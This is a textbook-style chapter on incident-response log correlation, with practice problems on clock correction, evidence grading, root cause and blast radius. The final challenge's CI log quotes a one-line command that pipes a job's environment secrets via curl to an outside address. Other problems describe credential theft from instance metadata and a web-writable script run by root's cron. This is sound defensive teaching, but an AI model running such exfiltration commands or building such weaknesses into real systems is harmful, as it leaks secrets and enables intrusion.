## Chapter 4 Synthesis: Correlation, Timelines, and Root Cause

### Cross-Unit Mental Model Map

```mermaid
flowchart TD
    A["Raw records from host, cloud, network"] --> B["Map to a shared schema<br/>(raw copy unchanged)"]
    A --> C["Correct clocks<br/>(keep the error margin)"]
    B --> D["Join on pivot keys<br/>(strength depends on the claim)"]
    C --> D
    D --> E["Trace from the anchor<br/>(what it used, what it made)"]
    E --> F["Grade each link<br/>Observed, Inferred, Unknown"]
    F --> G["Test rivals with<br/>disconfirming queries"]
    G -->|"new lead"| E
    G --> H["Supported timeline"]
    H --> I["Initial access (event)"]
    H --> J["Underlying weakness (condition)"]
    H --> K["Behavior names<br/>tactic, technique, procedure"]
    I --> L["Blast radius (reachable set)"]
    J --> L
    L --> M["Contain"]
    J --> N["Fix"]
    K --> O["Detect"]
```

Read it from top to bottom. A mistake near the top, such as an uncorrected clock or a bad join, is carried into everything below it.

### Side-by-Side Discrimination Table

| Confusable pair | Use the first when | Use the second when | What goes wrong if you mix them |
| --- | --- | --- | --- |
| **Time format** vs **clock correction** | You need every time written the same way, such as UTC | You need to compare times from clocks that may be wrong | A tidy UTC column hides a reversed order |
| **Normalizing** vs **correlating** | You need records to share field names and meanings | You need to argue that two records are connected | Rows in one table get treated as one actor |
| **Order** vs **cause** | The gap is larger than the combined clock error | A record or a stated reason links the two events | "Just before" becomes "caused" |
| **Strong key** vs **weak key** | The key directly supports your specific claim | The key only narrows the list of candidates | A shared IP address becomes proof of identity |
| **Observed** vs **Inferred** | A field in a record says it | You need an assumption to get there | Your assumption is repeated later as fact |
| **Inferred** vs **Unknown** | Records and a named assumption point to an answer | The records cannot support an answer | A plausible story fills the gap |
| **Anchor** vs **initial access** | You mean where your investigation started | You mean how the attacker got in | Everything before the alert is missed |
| **Initial access** vs **underlying weakness** | You are describing what happened | You are describing what to change | You block one request and leave the flaw |
| **Observed activity** vs **blast radius** | You mean what records show was used | You mean everything that could be reached | Stolen credentials stay valid |
| **Technique** vs **procedure** | The description still fits if the tool changes | You mean the exact commands and paths seen here | A detection matches one tool and misses the next |
| **Verified empty** vs **unverified empty** | The source records, retained and delivered the data | You have not checked all three | Missing data is read as innocence |

### Interleaved Practice Set

> [!question] Problem 1: The call that came too early  
> Host `app01` has a clock that reads **40 s ahead** of the reference (error ±1 s). Treat the cloud audit clock as accurate within ±1 s.
>
| Source | Clock reading | Record |
| --- | --- | --- |
| Cloud audit | 10:15:20 | `ListBuckets`, using a temporary key issued to the instance role of `app01`, source `203.0.113.9` |
| `app01` host audit | 10:15:50 | `curl` started, with the instance metadata credential address in its arguments |
>
> Which happened first? What can you claim about the link between them?

> [!check]- Answer & Why  
> **Correct the clock first.** True time ≈ reading − offset, so `10:15:50 − 40 s = 10:15:10`.
>
> The gap is 10 s and the combined error is 2 s. Since 10 > 2, `curl` started **before** the cloud call. The raw readings suggested the opposite.
>
| Claim | Grade | Reason |
| --- | --- | --- |
| `curl` started with that address as an argument | Observed | The host record says so |
| The cloud call used a key issued to the role of `app01` | Observed | The cloud record identifies the key and role |
| That `curl` run fetched the key used in the call | Inferred | Assumes it received a response and the same key was then used elsewhere |
| Who made the cloud call | Unknown | An address does not name a person |
>
> The key is strong for "which instance's credential" and weak for "which process took it". The outside source address does not clear `app01`, because credentials travel.

> [!question] Problem 2: Three hosts, one address  
> A network flow record shows the shared NAT address sending 800 MB to `198.51.100.23` between 10:02 and 10:09. Three hosts sit behind that address.
>
> - `web01` recorded a connection to that destination at 10:02. No source port was collected.
> - `web02` recorded a connection to that destination at 10:04. No source port was collected.
> - `web03` stopped sending telemetry at 09:55.
>
> A teammate writes: "`web01` exfiltrated 800 MB, since it connected first." Rewrite the finding.

> [!check]- Answer & Why  
> **A supportable finding:**
>
> - **Observed:** The shared NAT address sent 800 MB to `198.51.100.23` in that window.
> - **Observed:** `web01` and `web02` each recorded a connection to that destination.
> - **Unknown:** Which host or hosts sent the bytes, and what the bytes contained.
> - **Gap:** `web03` has no telemetry after 09:55, so it cannot be ruled out. The NAT hides the sender, which affects which hosts to contain. NAT translation records, or data buffered on `web03`, might settle it.
>
> **Why the teammate is wrong:** connecting first does not show who sent the most data. There are two recorded candidates and one unchecked host, so report all of them. "Exfiltrated" also adds a purpose that the flow record does not show.
>
> **Collection fix:** record source ports on host connection events and keep the NAT translation records.

> [!question] Problem 3: The scheduled script  
> All records below come from one host with one unchanged clock. The alert is the last row.
>
| Time | Record |
| --- | --- |
| 02:11:50 | Web log: `POST /upload` from `203.0.113.44`, status 200 |
| 02:11:50 | Audit: a `php-fpm` worker wrote `/var/www/app/maintenance/rotate.sh` |
| 02:15:00 | Process: `cron` started a shell running `rotate.sh` as root |
| 02:15:01 | Process: that shell started `curl` to `198.51.100.8` |
>
> The system configuration shows that root's crontab runs `rotate.sh` every 5 minutes, and that the web server user can write to that file.
>
> A teammate says: "Cron is the root cause. Delete the cron entry." Trace the chain, identify the entry point and weaknesses, and name the behaviors.

> [!check]- Answer & Why  
> **Trace backward:** `curl` came from the shell. The shell came from `cron`. A scheduler only does what it is told, so follow the file it ran. The file was written by `php-fpm`. That is a shared, long-lived service, so ask what input reached it. Do not blame everything it ever did.
>
| Link | Grade |
| --- | --- |
| `cron` ran `rotate.sh`, which started `curl` | Observed |
| A `php-fpm` worker wrote `rotate.sh` | Observed |
| The `POST /upload` request caused that write | Inferred: assumes this worker was handling that request |
| Who sent the request | Unknown: only an address is recorded |
>
> - **Initial access:** the upload request (Inferred).
> - **Weakness that may have allowed entry:** the upload handler can write outside its upload area (Inferred, so check the code).
> - **Weakness that widened reach:** root runs a file that the web user can change (Observed in configuration).
> - **Blast radius:** root on this host, including its stored secrets and whatever those secrets can reach.
>
> Deleting the cron entry stops this script from being run on schedule. It leaves the upload path open and does nothing about anything root may already have done or copied.
>
> **Names, as graded labels:** `T1190` Exploit Public-Facing Application (Initial Access), Inferred. `T1053.003` Cron (here Execution and Privilege Escalation, with possible Persistence). The procedure is the specific change to `rotate.sh` and the `curl` call.
>
> Because all rows share one unchanged clock, the offset cancels when you compare them. The two rows at 02:11:50 still cannot be ordered by time alone at this precision.

> [!question] Problem 4: "No data left"  
> On `db01`, an audit record shows `execve` of `scp` with `success=yes`. Its arguments name `dump.sql` and a destination at `198.51.100.60`.
>
> Five minutes later, a teammate searches flow logs for `203.0.113.44`, an address seen earlier in the incident. The search is empty, and the teammate writes: "No data left. Close it." Flow logs can arrive up to 15 minutes late.
>
> Find the errors and design a better query.

> [!check]- Answer & Why  
> **Errors:**
>
> 1. The wrong destination was searched. The command names `198.51.100.60`.
> 2. The logs may not have arrived yet, so the empty result carries no information.
> 3. One address is not a complete search.
>
> Also, `success=yes` shows only that `scp` **started**. It does not show that the file was transferred.
>
> **Better query:**
>
> - **Hypothesis:** no data left `db01`.
> - **Search:** all outbound flows from `db01` around the command time, including `198.51.100.60`, accounting for any NAT in the path.
> - **Killing result, written in advance:** an outbound flow to that destination with a byte count consistent with the file.
> - **Before trusting an empty result:** confirm that the sensor covers this path, the records are retained, and the delivery delay has passed.
>
> A verified empty result lets the hypothesis survive. It does not prove it.

### Novel Transfer Challenge

> [!question] The image nobody built  
> A **container image** is a packaged program. Its **digest** is a fingerprint of its exact contents. A **tag** such as `latest` is a name that can be moved to a different image.
>
> A production container connects to `203.0.113.50` at 14:20:05, which raises an alert. The cluster, registry and CI server clocks are accurate within ±1 s. The CI **runner** that writes job logs is **20 minutes fast** (error ±2 s).
>
| Source | Clock reading | Record |
| --- | --- | --- |
| Runner job log | 14:05:10 | A pull request job from an outside fork ran `env | curl --data-binary @- http://198.51.100.77/` |
| Registry | 13:58:30 | Image `report-api`, digest `sha256:9f3c…`, pushed with token `push-bot` from `198.51.100.77` |
| Cluster | 14:05:00 | Deployed `report-api:latest`, which resolved to digest `sha256:9f3c…` |
| Cluster | 14:20:05 | A process in that container connected to `203.0.113.50` |
>
> Pipeline settings show that fork jobs receive the `push-bot` token. That token can push to `report-api`, `billing-api` and `auth-api`.
>
> 1. Build the timeline and grade the links.
> 2. State the entry point, the weaknesses and the blast radius.
> 3. Give one competing hypothesis and a disconfirming query.
> 4. What do you do first?

> [!check]- Answer & Why  
> **1. Timeline**
>
> The runner time is `14:05:10 − 20 min = 13:45:10`. The job ran about 13 minutes **before** the push, although the raw reading placed it after both the push and the deployment.
>
| Corrected time | Event | Link to the previous event |
| --- | --- | --- |
| 13:45:10 | Fork job runs a command that sends its environment out | Start of the supported chain |
| 13:58:30 | Image pushed with `push-bot` | **Inferred:** the token was in that environment, arrived, and was reused. The matching address supports this |
| 14:05:00 | That digest is deployed | **Observed:** the digest matches the pushed one |
| 14:20:05 | The container connects out | **Observed** that this container runs that digest. **Inferred** that code added to the image made the connection |
>
> The digest is a strong key for "which image contents". The tag alone would be weak.
>
> **2. Entry, weaknesses, reach**
>
> - **Initial access (Inferred):** the outside pull request ran its command inside your pipeline.
> - **Weakness that allowed theft:** fork jobs receive a push token.
> - **Weakness that widened reach:** one token can push to three repositories.
> - **Weakness that carried it to production:** a newly pushed `latest` image could be deployed without verifying who built it.
> - **Blast radius:** all three repositories, every system that pulls from them, and whatever those containers have permission to reach.
>
> For `billing-api` and `auth-api`, check the push records. If coverage is verified and they are empty, write "no push recorded in the searched period". The token could still have pushed.
>
> **3. Competing hypothesis**
>
> The application was exploited while running, and the outbound connection has nothing to do with the image contents.
>
> - **Query:** compare the files and startup command in `sha256:9f3c…` with a trusted build of the reviewed source.
> - **Killing result for the implanted-image story:** no unexplained difference that could produce the connection. Account for normal differences between builds, such as timestamps.
> - If you find added code that contacts `203.0.113.50`, the implanted-image story gains strong support.
>
> **4. First actions**
>
> - Save the image by digest, the job log and the registry records.
> - Revoke `push-bot` right away. Removing the container does **not** cancel the token.
> - Contain the affected containers and redeploy a verified digest.
> - Stop fork jobs from receiving secrets.
>
> **Behavior name:** `T1525` Implant Internal Image (Persistence) is a candidate, graded Inferred until the image comparison is done. It names the method. The pipeline settings above are the weaknesses.
